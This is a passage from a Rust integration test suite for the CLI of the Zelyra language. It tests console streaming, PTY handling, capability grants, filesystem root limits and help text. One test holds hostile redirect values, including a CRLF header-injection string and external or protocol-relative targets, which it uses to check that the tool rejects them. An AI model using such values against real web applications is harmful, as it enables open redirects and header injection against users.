        String::from_utf8_lossy(&output.stderr).contains("step budget exceeded"),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_bytecode_console_preflight_requires_project_grant_before_prompt() {
    let directory = temporary_directory("bytecode-console-grant");
    fs::create_dir_all(&directory).unwrap();
    let project = directory.join("zelyra.toml");
    let source = directory.join("main.zyl");
    fs::write(
        &project,
        "[project]\nname = \"bytecode-console-grant\"\nversion = \"0.1.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = true\ndatabase = false\nnetwork = false\n",
    )
    .unwrap();
    fs::write(
        &source,
        "fn main() uses Console { answer = read_console(\"Input? \") }\n",
    )
    .unwrap();

    let granted = Command::new(binary())
        .args(["run", source.to_str().unwrap(), "--backend", "bytecode"])
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(
        granted.status.success(),
        "{}",
        String::from_utf8_lossy(&granted.stderr)
    );
    assert_eq!(granted.stdout, b"Input? ");

    fs::write(
        &project,
        "[project]\nname = \"bytecode-console-grant\"\nversion = \"0.1.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = false\ndatabase = false\nnetwork = false\n",
    )
    .unwrap();
    let denied = run(&["run", source.to_str().unwrap(), "--backend", "bytecode"]);
    assert!(!denied.status.success());
    assert!(denied.stdout.is_empty());
    let stderr = String::from_utf8_lossy(&denied.stderr);
    assert!(stderr.contains("Console"), "{stderr}");
    assert!(stderr.contains("E-CAP-001"), "{stderr}");
    assert!(stderr.contains("not enabled by the project"), "{stderr}");
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn streaming_console_output_preserves_order_across_inputs_loops_branches_and_calls() {
    let source = r#"
fn print_before_input() {
    print("Ausgabe VOR der Eingabe")
}

fn main() uses Console {
    print_before_input()
    first = read_console("Erste Eingabe: ")
    if first == Some("eins") {
        print("Ausgabe ZWISCHEN den Eingaben")
    } else {
        print("Unerwartete erste Eingabe")
    }
    mutable step = 0
    while step < 2 {
        print("Schleifen-Ausgabe")
        step = step + 1
    }
    second = read_console("Zweite Eingabe: ")
    print("Ausgabe NACH der Eingabe")
}
"#;
    let (directory, path) = temporary_project_source("streaming-console-order", source);
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"streaming-console-order\"\nversion = \"0.1.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = true\ndatabase = false\nnetwork = false\n",
    )
    .unwrap();

    let expected = concat!(
        "Ausgabe VOR der Eingabe\n",
        "Erste Eingabe: ",
        "Ausgabe ZWISCHEN den Eingaben\n",
        "Schleifen-Ausgabe\n",
        "Schleifen-Ausgabe\n",
        "Zweite Eingabe: ",
        "Ausgabe NACH der Eingabe\n"
    );
    for backend in ["ast", "mir", "bytecode"] {
        let mut child =
            InteractiveRun::spawn(&["run", path.to_str().unwrap(), "--backend", backend]);
        child.expect("Ausgabe VOR der Eingabe\nErste Eingabe: ");
        child.send_line("eins");
        child.expect(
            "Ausgabe ZWISCHEN den Eingaben\nSchleifen-Ausgabe\nSchleifen-Ausgabe\nZweite Eingabe: ",
        );
        child.send_line("zwei");
        child.expect("Ausgabe NACH der Eingabe\n");
        child.finish(expected);
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn parallel_console_prompts_follow_source_order_across_backends() {
    let source = r#"
fn ask(message: String) -> String? uses Console {
    print(message)
    return read_console("Answer: ")
}
fn main() uses Console {
    parallel {
        left = await ask("First")
        right = await ask("Second")
    }
    if left == Some("one") && right == Some("two") {
        print("Both answers match")
    }
}
"#;
    let (directory, path) = temporary_project_source("parallel-console-prompts", source);
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"parallel-console-prompts\"\nversion = \"0.1.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = true\n",
    )
    .unwrap();
    for backend in ["ast", "mir", "bytecode"] {
        let mut child =
            InteractiveRun::spawn(&["run", path.to_str().unwrap(), "--backend", backend]);
        child.expect("First\nAnswer: ");
        child.send_line("one");
        child.expect("Second\nAnswer: ");
        child.send_line("two");
        child.expect("Both answers match\n");
        child.finish("First\nAnswer: Second\nAnswer: Both answers match\n");
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn streaming_console_output_is_visible_while_a_long_program_is_running() {
    let source = r#"
fn main() uses Console {
    print("Program läuft")
    mutable work = 0
    while work < 50000 {
        work = work + 1
    }
    answer = read_console("Weiter: ")
    print("Programm beendet")
}
"#;
    let (directory, path) = temporary_project_source("streaming-long-run", source);
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"streaming-long-run\"\nversion = \"0.1.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = true\ndatabase = false\nnetwork = false\n",
    )
    .unwrap();
    let expected = "Program läuft\nWeiter: Programm beendet\n";
    for backend in ["ast", "mir", "bytecode"] {
        let mut child = InteractiveRun::spawn(&[
            "run",
            path.to_str().unwrap(),
            "--backend",
            backend,
            "--max-steps",
            "1000000",
        ]);
        child.expect("Program läuft\n");
        child.expect("Weiter: ");
        child.send_line("weiter");
        child.expect("Programm beendet\n");
        child.finish(expected);
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn streaming_console_output_is_written_once_to_redirected_files_and_pipes() {
    let source = r#"
fn main() uses Console {
    print("before file input")
    answer = read_console("file prompt: ")
    print("after file input")
}
"#;
    let (directory, path) = temporary_project_source("streaming-redirect", source);
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"streaming-redirect\"\nversion = \"0.1.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = true\ndatabase = false\nnetwork = false\n",
    )
    .unwrap();

    for backend in ["ast", "mir", "bytecode"] {
        let stdout_path = directory.join(format!("{backend}.stdout"));
        let stdout_file = fs::File::create(&stdout_path).unwrap();
        let mut child = Command::new(binary())
            .args(["run", path.to_str().unwrap(), "--backend", backend])
            .stdin(Stdio::piped())
            .stdout(Stdio::from(stdout_file))
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        child
            .stdin
            .as_mut()
            .unwrap()
            .write_all(b"answer\n")
            .unwrap();
        child.stdin.take();
        let output = child.wait_with_output().unwrap();
        assert!(
            output.status.success(),
            "{}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(
            fs::read(&stdout_path).unwrap(),
            b"before file input\nfile prompt: after file input\n"
        );
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn streaming_console_output_survives_runtime_errors_on_every_backend() {
    let source = "fn main() { print(\"visible before runtime failure\"); print(1 / 0) }";
    let (directory, path) = temporary_project_source("streaming-runtime-error", source);
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&["run", path.to_str().unwrap(), "--backend", backend]);
        assert!(!output.status.success(), "{backend} unexpectedly succeeded");
        assert_eq!(output.stdout, b"visible before runtime failure\n");
        assert!(String::from_utf8_lossy(&output.stderr).contains("division by zero"));
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn official_number_guessing_game_runs_interactively_on_every_backend() {
    let source = include_str!("../../examples/number_guessing_game/main.zyl");
    let (directory, path) = temporary_project_source("number-guessing-game", source);
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"number-guessing-game\"\nversion = \"0.1.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = true\nrandom = true\ndatabase = false\nnetwork = false\n",
    )
    .unwrap();
    let expected = concat!(
        "Your guess: Enter a whole number.\n",
        "Your guess: Too low.\n",
        "Your guess: Correct!\n"
    );

    for backend in ["ast", "mir", "bytecode"] {
        let mut child = InteractiveRun::spawn(&[
            "run",
            path.to_str().unwrap(),
            "--entry",
            "play",
            "--entry-args",
            "[42]",
            "--backend",
            backend,
        ]);
        child.expect("Your guess: ");
        child.send_line("not-a-number");
        child.expect("Enter a whole number.\nYour guess: ");
        child.send_line("20");
        child.expect("Too low.\nYour guess: ");
        child.send_line("42");
        child.expect("Correct!\n");
        child.finish(expected);
    }
    fs::remove_dir_all(directory).unwrap();
}

#[cfg(unix)]
#[test]
fn interactive_console_output_flushes_to_a_pty_on_every_backend() {
    use std::os::fd::{AsRawFd, FromRawFd};

    let source = r#"
fn main() uses Console {
    print("PTY output before input")
    answer = read_console("PTY prompt: ")
    print("PTY output after input")
}
"#;
    let (directory, path) = temporary_project_source("streaming-pty", source);
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"streaming-pty\"\nversion = \"0.1.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nconsole = true\ndatabase = false\nnetwork = false\n",
    )
    .unwrap();

    for backend in ["ast", "mir", "bytecode"] {
        let (mut master_fd, mut slave_fd) = (-1, -1);
        let opened = unsafe {
            libc::openpty(
                &mut master_fd,
                &mut slave_fd,
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
            )
        };
        assert_eq!(
            opened,
            0,
            "openpty failed: {}",
            std::io::Error::last_os_error()
        );
        let slave = unsafe { fs::File::from_raw_fd(slave_fd) };
        let mut settings = unsafe { std::mem::zeroed::<libc::termios>() };
        assert_eq!(
            unsafe { libc::tcgetattr(slave.as_raw_fd(), &mut settings) },
            0,
            "tcgetattr failed"
        );
        unsafe { libc::cfmakeraw(&mut settings) };
        assert_eq!(
            unsafe { libc::tcsetattr(slave.as_raw_fd(), libc::TCSANOW, &settings) },
            0,
            "tcsetattr failed"
        );

        let mut child = Command::new(binary())
            .args(["run", path.to_str().unwrap(), "--backend", backend])
            .stdin(Stdio::from(slave.try_clone().unwrap()))
            .stdout(Stdio::from(slave))
            .stderr(Stdio::piped())
            .spawn()
            .expect("Zelyra should start on a pseudo-terminal");
        let mut master = unsafe { fs::File::from_raw_fd(master_fd) };
        pty_expect(
            &mut master,
            &mut child,
            "PTY output before input\nPTY prompt: ",
        );
        master.write_all(b"ok\n").unwrap();
        pty_expect(&mut master, &mut child, "PTY output after input\n");
        let status = child.wait().expect("PTY child should exit");
        assert!(
            status.success(),
            "PTY backend {backend} exited with {status}"
        );
        drop(master);
    }
    fs::remove_dir_all(directory).unwrap();
}

#[cfg(unix)]
#[test]
fn interactive_init_collects_database_settings_and_hides_password_input() {
    use std::os::fd::FromRawFd;

    let directory = temporary_directory("interactive-init-database");
    let mut master_fd = -1;
    let mut slave_fd = -1;
    let result = unsafe {
        libc::openpty(
            &mut master_fd,
            &mut slave_fd,
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
        )
    };
    assert_eq!(
        result,
        0,
        "openpty failed: {}",
        std::io::Error::last_os_error()
    );
    let slave = unsafe { fs::File::from_raw_fd(slave_fd) };
    let mut settings = unsafe { std::mem::zeroed::<libc::termios>() };
    assert_eq!(unsafe { libc::tcgetattr(slave_fd, &mut settings) }, 0);
    settings.c_lflag |= libc::ECHO | libc::ICANON;
    settings.c_oflag |= libc::OPOST | libc::ONLCR;
    assert_eq!(
        unsafe { libc::tcsetattr(slave_fd, libc::TCSANOW, &settings) },
        0
    );
    let mut command = Command::new(binary());
    command
        .args(["init", directory.to_str().unwrap()])
        .stdin(Stdio::from(slave.try_clone().unwrap()))
        .stdout(Stdio::from(slave))
        .stderr(Stdio::piped());
    command.env("ZELYRA_COLOR", "never");
    let mut child = command
        .spawn()
        .expect("interactive init should start on a pseudo-terminal");
    let mut master = unsafe { fs::File::from_raw_fd(master_fd) };

    pty_expect(&mut master, &mut child, "Configure a database now? [y/N] ");
    master.write_all(b"y\n").unwrap();
    pty_expect(
        &mut master,
        &mut child,
        "y\r\nDatabase type [mariadb/postgres, default mariadb]: ",
    );
    master.write_all(b"postgres\n").unwrap();
    pty_expect(
        &mut master,
        &mut child,
        "postgres\r\nDatabase host [127.0.0.1]: ",
    );
    master.write_all(b"\n").unwrap();
    pty_expect(&mut master, &mut child, "\r\nDatabase port [5432]: ");
    master.write_all(b"\n").unwrap();
    let default_database = directory.file_name().unwrap().to_string_lossy();
    pty_expect(
        &mut master,
        &mut child,
        &format!("\r\nDatabase name [{default_database}]: "),
    );
    master.write_all(b"accounts\n").unwrap();
    pty_expect(
        &mut master,
        &mut child,
        "accounts\r\nDatabase username [zelyra]: ",
    );
    master.write_all(b"demo_user\n").unwrap();
    pty_expect(
        &mut master,
        &mut child,
        "demo_user\r\nDatabase password (input hidden): ",
    );
    master.write_all(b"hidden-init-secret\n").unwrap();
    pty_expect(
        &mut master,
        &mut child,
        "\r\nTest the connection and initialize the schema now? [y/N] ",
    );
    master.write_all(b"n\n").unwrap();
    pty_expect(&mut master, &mut child, "n\r\ncreated Zelyra project");
    let status = child.wait().expect("interactive init should exit");
    assert!(status.success());
    assert!(fs::read_to_string(directory.join(".env"))
        .unwrap()
        .contains("hidden-init-secret"));
    assert!(fs::read_to_string(directory.join(".env.example"))
        .unwrap()
        .contains("<password>"));
    assert!(fs::read_to_string(directory.join(".env"))
        .unwrap()
        .contains("demo_user:hidden-init-secret@127.0.0.1:5432/accounts"));
    fs::remove_dir_all(directory).unwrap();
}

#[cfg(unix)]
fn pty_expect(master: &mut fs::File, child: &mut Child, expected: &str) {
    use std::os::fd::AsRawFd;

    for (offset, expected_byte) in expected.bytes().enumerate() {
        let mut descriptor = libc::pollfd {
            fd: master.as_raw_fd(),
            events: libc::POLLIN,
            revents: 0,
        };
        let ready = unsafe { libc::poll(&mut descriptor, 1, 3_000) };
        if ready <= 0 {
            let _ = child.kill();
            let _ = child.wait();
            let mut stderr = String::new();
            if let Some(stderr_pipe) = child.stderr.as_mut() {
                let _ = stderr_pipe.read_to_string(&mut stderr);
            }
            panic!("timed out waiting for PTY bytes {expected:?}; stderr={stderr}");
        }
        let mut actual = [0_u8; 1];
        master
            .read_exact(&mut actual)
            .expect("PTY byte should be readable");
        assert_eq!(
            actual[0], expected_byte,
            "PTY output order differs at byte {offset} of {expected:?}"
        );
    }
}

#[test]
fn run_bytecode_file_reads_use_project_roots_and_fail_closed_outside_them() {
    let directory = temporary_directory("bytecode-file-read-roots");
    let data = directory.join("data");
    fs::create_dir_all(&data).unwrap();
    fs::write(data.join("input.txt"), "approved input\n").unwrap();
    fs::write(directory.join("outside.txt"), "private input\n").unwrap();
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"bytecode-file-read\"\nversion = \"0.1.0\"\nzelyra = \"0.1\"\n\n[capabilities]\nfilesystem = true\ndatabase = false\nnetwork = false\n\n[filesystem]\nread_roots = [\"data\"]\nwrite_roots = [\"data\"]\n",
    )
    .unwrap();
    let source = directory.join("main.zyl");
    fs::write(
        &source,
        "fn main() uses FileSystem { print(read_text(\"data/input.txt\")) }\n",
    )
    .unwrap();
    let allowed = run(&["run", source.to_str().unwrap(), "--backend", "bytecode"]);
    assert!(
        allowed.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&allowed.stdout),
        String::from_utf8_lossy(&allowed.stderr)
    );
    assert_eq!(allowed.stdout, b"approved input\n\n");

    fs::write(
        &source,
        "fn main() uses FileSystem { write_text(\"data/output.txt\", \"written\"); print(read_text(\"data/output.txt\")) }\n",
    )
    .unwrap();
    let write_allowed = run(&["run", source.to_str().unwrap(), "--backend", "bytecode"]);
    assert!(
        write_allowed.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&write_allowed.stdout),
        String::from_utf8_lossy(&write_allowed.stderr)
    );
    assert_eq!(write_allowed.stdout, b"written\n");
    assert_eq!(
        fs::read_to_string(data.join("output.txt")).unwrap(),
        "written"
    );

    fs::write(
        &source,
        "fn main() uses FileSystem { print(read_text(\"outside.txt\")) }\n",
    )
    .unwrap();
    let denied = run(&["run", source.to_str().unwrap(), "--backend", "bytecode"]);
    assert!(!denied.status.success());
    assert!(denied.stdout.is_empty());
    let stderr = String::from_utf8_lossy(&denied.stderr);
    assert!(stderr.contains("E-RUNTIME-001"), "{stderr}");
    assert!(stderr.contains("outside the configured roots"), "{stderr}");
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_mir_backend_retains_output_from_parallel_branches() {
    let source = r#"
fn fetch_left() -> Int { print("first") return 1 }
fn fetch_right() -> Int { print("second") return 2 }
fn main() -> Int {
    parallel {
        left = await fetch_left()
        right = await fetch_right()
    }
    return left + right
}
"#;
    let (directory, path) = temporary_project_source("mir-parallel-output", source);
    let output = run(&["run", path.to_str().unwrap(), "--backend", "mir"]);
    assert_eq!(output.status.code(), Some(3));
    assert_eq!(String::from_utf8_lossy(&output.stdout), "first\nsecond\n");
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_rejects_unknown_or_repeated_backend_selection() {
    let (directory, path) = temporary_project_source("backend-option", "fn main() {}");
    let unknown = run(&["run", path.to_str().unwrap(), "--backend", "native"]);
    assert_eq!(unknown.status.code(), Some(2));
    assert!(
        String::from_utf8_lossy(&unknown.stderr).contains("requires `ast`, `mir`, or `bytecode`")
    );

    let duplicate = run(&[
        "run",
        path.to_str().unwrap(),
        "--backend",
        "mir",
        "--backend",
        "ast",
    ]);
    assert_eq!(duplicate.status.code(), Some(2));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_help_documents_backend_default_and_mir_limit() {
    let output = run(&["run", "--help"]);
    assert!(output.status.success());
    let help = String::from_utf8_lossy(&output.stdout);
    assert!(help.contains("--backend ast|mir|bytecode"));
    assert!(help.contains("100.000 Schritte"));
    assert!(help.contains("AST bleibt Standard"));
    assert!(help.contains("--optimize-mir"));
}

#[test]
fn form_validate_covers_valid_and_invalid_inputs_without_database_access() {
    let source = example("customer_form.zyl");
    let valid = run(&[
        "form",
        "validate",
        source.to_str().unwrap(),
        "CustomerCreate",
        "name=Anna",
        "email=anna@example.org",
    ]);
    assert!(valid.status.success());
    assert!(String::from_utf8_lossy(&valid.stdout).contains("valid: CustomerCreate"));

    let invalid = run(&[
        "form",
        "validate",
        source.to_str().unwrap(),
        "CustomerCreate",
        "name=Anna",
        "email=not-an-email",
    ]);
    assert!(!invalid.status.success());
    assert!(String::from_utf8_lossy(&invalid.stderr).contains("E-FORM-004"));
}

#[test]
fn check_rejects_external_or_header_injecting_form_redirects() {
    let (directory, path) = temporary_project_source(
        "form-redirect-local",
        "form Contact { field email: Email {} action send { redirect \"/done?ok=1\" } } fn main() {}",
    );
    let output = Command::new(binary())
        .args(["check", path.to_str().unwrap()])
        .output()
        .expect("check command should run");
    assert!(
        output.status.success(),
        "local redirect should be accepted: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    fs::remove_dir_all(directory).unwrap();

    for (name, target) in [
        ("external", "https://outside.example/path"),
        ("protocol-relative", "//outside.example/path"),
        ("backslash", "/\\outside.example/path"),
        (
            "header-injection",
            "/done\r\nLocation: https://outside.example",
        ),
    ] {
        let source = format!(
            "form Contact {{ field email: Email {{}} action send {{ redirect {target:?} }} }} fn main() {{}}"
        );
        let (directory, path) = temporary_project_source(&format!("form-redirect-{name}"), &source);
        let output = Command::new(binary())
            .args(["check", path.to_str().unwrap(), "--format", "json"])
            .output()
            .expect("check command should run");
        assert!(!output.status.success(), "accepted redirect {target:?}");
        assert!(output.stderr.is_empty());
        let diagnostics: serde_json::Value = serde_json::from_slice(&output.stdout)
            .expect("check should return structured diagnostics");
        assert_eq!(diagnostics["success"], false);
        assert!(
            diagnostics["diagnostics"]
                .as_array()
                .unwrap()
                .iter()
                .any(|diagnostic| diagnostic["code"] == "E-FORM-007"),
            "missing redirect diagnostic for {target:?}: {diagnostics}"
        );
        fs::remove_dir_all(directory).unwrap();
    }
}

#[test]
fn every_documented_cli_command_has_specific_nested_help() {
    let overview = run(&["--help"]);
    assert!(overview.status.success());
    let overview = String::from_utf8_lossy(&overview.stderr);
    for command in [
        "zelyra routes",
        "zelyra editor",
        "zelyra text edit",
        "zelyra outbox",
        "zelyra package lock",
        "zelyra db <create|setup|bootstrap|inspect|map|plan|apply|history>",
        "zelyra files transfers <setup|list|recover>",
        "zelyra privacy setup-ledger <file.zyl>",
    ] {
        assert!(
            overview.contains(command),
            "top-level help omitted {command}"
        );
    }
    let command_help = [
        &["--tutorial", "invoice", "--help"][..],
        &["update", "--help"],
        &["new", "--help"],
        &["init", "--help"],
        &["setup", "--help"],
        &["setup", "--web", "--help"],
        &["check", "--help"],
        &["fmt", "--help"],
        &["impact", "--help"],
        &["edit", "--help"],
        &["text", "--help"],
        &["text", "edit", "--help"],
        &["context", "--help"],
        &["config", "--help"],
        &["build", "--help"],
        &["run", "--help"],
        &["serve", "--help"],
        &["routes", "--help"],
        &["editor", "--help"],
        &["module", "plan", "--help"],
        &["module", "bundle", "--help"],
        &["package", "--help"],
        &["package", "lock", "--help"],
        &["doctor", "--help"],
        &["verify", "--help"],
        &["doc", "--help"],
        &["auth", "hash-password", "--help"],
        &["auth", "role", "--help"],
        &["auth", "role-permission", "--help"],
        &["audit", "inspect", "--help"],
        &["audit", "export", "--help"],
        &["audit", "verify", "--help"],
        &["audit", "prune", "--help"],
        &["form", "validate", "--help"],
        &["files", "--help"],
        &["files", "transfers", "--help"],
        &["privacy", "--help"],
        &["privacy", "setup-ledger", "--help"],
        &["help", "privacy"],
        &["help", "privacy", "setup-ledger"],
        &["db", "create", "--help"],
        &["db", "setup", "--help"],
        &["db", "bootstrap", "--help"],
        &["db", "inspect", "--help"],
        &["db", "map", "--help"],
        &["db", "plan", "--help"],
        &["db", "apply", "--help"],
        &["db", "history", "--help"],
        &["outbox", "setup", "--help"],
        &["outbox", "list", "--help"],
        &["outbox", "requeue", "--help"],
        &["outbox", "run", "--help"],
    ];
    for language in ["de", "en"] {
        for arguments in command_help {
            let output = Command::new(binary())
                .args(arguments)
                .env("ZELYRA_LANGUAGE", language)
                .output()
                .expect("zelyra help should run");
            assert!(
                output.status.success(),
                "{language} help failed for {arguments:?}: {}",
                String::from_utf8_lossy(&output.stderr)
            );
            let help = String::from_utf8_lossy(&output.stdout);
            assert!(
                !help.contains("Detailed help is not available"),
                "missing specific English help for {arguments:?}"
            );
            assert!(
                !help.contains("Detaillierte Hilfe ist für diesen Befehl noch nicht verfügbar"),
                "missing specific German help for {arguments:?}"
            );
        }
    }
}

#[test]
fn storage_transfer_and_privacy_ledger_help_is_reachable_in_both_languages() {
    for (language, transfer_detail, ledger_detail) in [
        (
            "de",
            "begrenzte Transfer-Metadaten",
            "Optionen: keine. Der Befehl ändert das Datenbankschema",
        ),
        (
            "en",
            "bounded transfer metadata",
            "Options: none. This command changes the database schema",
        ),
    ] {
        let overview = Command::new(binary())
            .arg("--help")
            .env("ZELYRA_LANGUAGE", language)
            .output()
            .unwrap();
        assert!(overview.status.success());
        let overview = String::from_utf8_lossy(&overview.stderr);
        assert!(overview.contains("zelyra files transfers <setup|list|recover>"));
        assert!(overview.contains("zelyra privacy setup-ledger <file.zyl>"));

        for arguments in [
            &["files", "transfers", "--help"][..],
            &["help", "files", "transfers"][..],
        ] {
            let output = Command::new(binary())
                .args(arguments)
                .env("ZELYRA_LANGUAGE", language)
                .output()
                .unwrap();
            assert!(output.status.success());
            let help = String::from_utf8_lossy(&output.stdout);
            assert!(
                help.contains("zelyra files transfers"),
                "{language}: {help}"
            );
            assert!(help.contains(transfer_detail), "{language}: {help}");
        }

        for arguments in [
            &["privacy", "setup-ledger", "--help"][..],
            &["help", "privacy", "setup-ledger"][..],
        ] {
            let output = Command::new(binary())
                .args(arguments)
                .env("ZELYRA_LANGUAGE", language)
                .output()
                .unwrap();
            assert!(output.status.success());
            let help = String::from_utf8_lossy(&output.stdout);
            assert!(
                help.contains("zelyra privacy setup-ledger <") && help.contains(ledger_detail),
                "{language}: {help}"
            );
        }
    }
}

#[test]
fn verify_help_documents_smt_trust_and_fail_closed_statuses_in_both_languages() {
    for (language, expected_fragment) in [
        ("de", "nicht unabhängig als Beweis geprüft"),
        ("en", "not independently proof-checked"),
    ] {
        let output = Command::new(binary())
            .args(["verify", "--help"])
            .env("ZELYRA_LANGUAGE", language)
            .output()
            .unwrap();
        assert!(output.status.success());
        let help = String::from_utf8_lossy(&output.stdout);
        assert!(help.contains("SMT-LIB"));
        assert!(help.contains("UNVERIFIED"));
        assert!(help.contains(expected_fragment), "{language}: {help}");
    }
}

fn example(name: &str) -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("examples")
        .join(name)
}

fn temporary_source(name: &str, source: &str) -> PathBuf {
    let directory = std::env::temp_dir().join(format!(
        "zelyra-machine-interface-{}-{}",
        std::process::id(),
        name
    ));
    fs::create_dir_all(&directory).expect("temporary directory should be created");
    let path = directory.join("main.zyl");
    fs::write(&path, source).expect("temporary source should be written");
    path
}

fn temporary_project_source(name: &str, source: &str) -> (PathBuf, PathBuf) {
    let directory = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join(format!(".zelyra-edit-test-{}-{}", std::process::id(), name));
    fs::create_dir_all(&directory).expect("temporary project should be created");
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"edit-test\"\nversion = \"0.1.39\"\nzelyra = \"0.1\"\n\n[capabilities]\ndatabase = false\nnetwork = false\n",
    )
    .expect("temporary project config should be written");
    let source_path = directory.join("main.zyl");
    fs::write(&source_path, source).expect("temporary project source should be written");
    (directory, source_path)
}

struct TemporaryDatabase {
    admin_url: String,
    name: String,
    postgres: bool,
}

impl Drop for TemporaryDatabase {
    fn drop(&mut self) {
        let statement = if self.postgres {
            format!("DROP DATABASE IF EXISTS \"{}\"", self.name)
        } else {
            format!("DROP DATABASE IF EXISTS `{}`", self.name)
        };
        if self.postgres {
            let _ = zelyra_database::query_postgres(&self.admin_url, &statement);
        } else {
            let _ = zelyra_database::query_mariadb(&self.admin_url, &statement);
        }
    }
}

fn database_url_with_name(database_url: &str, name: &str) -> String {
    let (scheme, rest) = database_url
        .split_once("://")
        .expect("test database URL must contain a scheme");
    let (authority, path) = rest
        .split_once('/')
        .expect("test database URL must contain a database name");
    let suffix = path.find('?').map(|index| &path[index..]).unwrap_or("");
    format!("{scheme}://{authority}/{name}{suffix}")
}

#[cfg(unix)]
fn spawn_in_process_group(command: &mut Command) -> std::io::Result<std::process::Child> {
    use std::os::unix::process::CommandExt;

    command.process_group(0).spawn()
}

#[cfg(not(unix))]
fn spawn_in_process_group(command: &mut Command) -> std::io::Result<std::process::Child> {
    command.spawn()
}

#[cfg(unix)]
fn kill_process_group(child: &std::process::Child) -> bool {
    Command::new("kill")
        .args(["-KILL", "--", &format!("-{}", child.id())])
        .status()
        .is_ok_and(|status| status.success())
}

#[cfg(not(unix))]
fn kill_process_group(_child: &std::process::Child) -> bool {
    false
}

#[cfg(unix)]
fn temporary_solver(directory: &Path, name: &str, script: &str) -> PathBuf {
    use std::os::unix::fs::PermissionsExt;

    let path = directory.join(name);
    fs::write(&path, format!("#!/bin/sh\n{script}\n")).expect("solver script should be written");
    let mut permissions = fs::metadata(&path)
        .expect("solver script metadata should be available")
        .permissions();
    permissions.set_mode(0o700);
    fs::set_permissions(&path, permissions).expect("solver should be executable");
    path
}

#[test]
fn native_commands_and_schedules_are_listed_validated_run_and_exported_as_preview() {
    let source = r#"
command report_status {
    handler: report_status
    description: "Print the current business status"
}
schedule morning_status {
    command: report_status
    cron: "0 8 * * 1-5"
    timezone: "Europe/Berlin"
}
fn report_status() { print("ready") }
fn main() { }
"#;
    let (directory, path) = temporary_project_source("native-tasks", source);

    let commands = run(&["task", "list", path.to_str().unwrap(), "--json"]);
    assert!(
        commands.status.success(),
        "{}",
        String::from_utf8_lossy(&commands.stderr)
    );
    let command_json: serde_json::Value = serde_json::from_slice(&commands.stdout).unwrap();
    assert_eq!(command_json["commands"][0]["name"], "report_status");
    assert_eq!(command_json["commands"][0]["handler"], "report_status");

    let schedules = run(&["schedule", "list", path.to_str().unwrap(), "--json"]);
    assert!(
        schedules.status.success(),
        "{}",
        String::from_utf8_lossy(&schedules.stderr)
    );
    let schedule_json: serde_json::Value = serde_json::from_slice(&schedules.stdout).unwrap();
    assert_eq!(schedule_json["schedules"][0]["cron"], "0 8 * * 1-5");

    let config_home = directory.join("isolated-config");
    fs::create_dir_all(&config_home).unwrap();
    let status = Command::new(binary())
        .args(["schedule", "status", path.to_str().unwrap(), "--json"])
        .env("XDG_CONFIG_HOME", &config_home)
        .output()
        .expect("schedule status command should run");
    assert!(
        status.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&status.stdout),
        String::from_utf8_lossy(&status.stderr)
    );
    let status_json: serde_json::Value = serde_json::from_slice(&status.stdout).unwrap();
    assert_eq!(status_json["schema_version"], 1);
    assert_eq!(status_json["declared_schedule_count"], 1);
    assert_eq!(status_json["service_installed"], false);
    assert_eq!(status_json["service_active"], false);
    assert_eq!(status_json["scheduler_active"], false);
    assert_eq!(status_json["schedules"][0]["name"], "morning_status");

    let execution = run(&["task", "run", path.to_str().unwrap(), "report_status"]);
    assert!(
        execution.status.success(),
        "{}",
        String::from_utf8_lossy(&execution.stderr)
    );
    assert_eq!(String::from_utf8_lossy(&execution.stdout).trim(), "ready");

    let preview = run(&[
        "schedule",
        "export",
        path.to_str().unwrap(),
        "--format",
        "cron",
    ]);
    assert!(
        preview.status.success(),
        "{}",
        String::from_utf8_lossy(&preview.stderr)
    );
    let cron = String::from_utf8_lossy(&preview.stdout);
    assert!(cron.contains("CRON_TZ=Europe/Berlin\n0 8 * * 1-5"));
    assert!(cron.contains("schedule trigger"));
    assert!(cron.contains("--name 'morning_status'"));
    assert!(String::from_utf8_lossy(&preview.stderr).contains("did not install or enable"));

    let deploy_dir = directory.join("deploy");
    fs::create_dir(&deploy_dir).unwrap();
    let exported = run(&[
        "schedule",
        "export",
        path.to_str().unwrap(),
        "--output",
        "deploy/zelyra.cron",
    ]);
    assert!(
        exported.status.success(),
        "{}",
